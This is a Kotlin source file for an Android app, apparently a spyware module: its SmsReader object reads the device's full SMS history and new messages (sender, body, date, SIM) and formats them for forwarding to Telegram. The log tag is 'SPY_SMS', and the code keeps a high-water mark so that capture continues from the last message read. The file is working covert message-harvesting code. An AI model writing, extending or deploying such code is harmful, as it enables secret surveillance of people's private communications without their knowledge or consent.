package com.officine.app.sms

import android.Manifest
import android.content.Context
import android.content.pm.PackageManager
import android.database.Cursor
import android.provider.Telephony
import android.util.Log
import com.officine.app.Db
import com.officine.app.core.Prefs
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale

/** Lit le stockage SMS et le met en file d'envoi, avec un high-water mark sur _id. */
object SmsReader {
    private const val TAG = "SPY_SMS"
    private val PROJECTION = arrayOf("_id", "address", "body", "date", "type", "sub_id")

    fun hasPermission(ctx: Context): Boolean =
        ctx.checkSelfPermission(Manifest.permission.READ_SMS) == PackageManager.PERMISSION_GRANTED

    /** Backfill : tout l'historique. */
    fun readAll(ctx: Context): Int = read(ctx, 0L, all = true)

    /** Incrémental : uniquement les _id supérieurs au dernier mémorisé. */
    fun readSince(ctx: Context): Int = read(ctx, Prefs.lastSmsId(ctx), all = false)

    /** Retourne le nombre de messages lus, ou -1 si la lecture a échoué. */
    private fun read(ctx: Context, since: Long, all: Boolean): Int {
        if (!hasPermission(ctx)) {
            Log.w(TAG, "READ_SMS non accordé : lecture ignorée")
            return 0
        }
        val selection = if (all) null else "_id > ?"
        val args = if (all) null else arrayOf(since.toString())
        val texts = ArrayList<String>()
        var maxId = since
        try {
            ctx.contentResolver.query(Telephony.Sms.CONTENT_URI, PROJECTION, selection, args, "_id ASC")?.use { c ->
                while (c.moveToNext()) {
                    val id = c.getLong(0)
                    if (id > maxId) maxId = id
                    texts += format(c)
                }
            }
        } catch (e: Exception) {
            Log.w(TAG, "Lecture SMS impossible : ${e.javaClass.simpleName} ${e.message}")
            return -1
        }
        // Le high-water mark n'avance qu'une fois la mise en file réussie : sinon ces SMS seraient perdus.
        val enqueued = try {
            if (texts.isNotEmpty()) Db(ctx).use { it.enqueueAll(texts) }
            true
        } catch (e: Exception) {
            Log.w(TAG, "Mise en file SMS impossible : ${e.javaClass.simpleName} ${e.message}")
            false
        }
        if (!enqueued) return -1
        if (all || maxId > since) Prefs.setLastSmsId(ctx, maxId)
        Log.d(TAG, "Lecture SMS (${if (all) "historique" else "depuis $since"}) : ${texts.size} message(s), lastSmsId=$maxId")
        return texts.size
    }

    /** Format envoyé à Telegram, commun à l'historique et aux SMS entrants. */
    fun format(address: String?, body: String?, date: Long, type: Int, subId: String?): String {
        val whenText = SimpleDateFormat("dd/MM/yyyy HH:mm", Locale.FRANCE).format(Date(date))
        val title = if (type == 2) "SMS envoye" else "SMS recu" // 2 = MESSAGE_TYPE_SENT
        return "$title\nDe : ${address.orEmpty()}\nSIM ${subId ?: "?"} | $whenText\n\n${body.orEmpty()}"
    }

    private fun format(c: Cursor): String = format(
        address = c.getString(1),
        body = c.getString(2),
        date = c.getLong(3),
        type = c.getInt(4),
        subId = c.getString(5),
    )
}
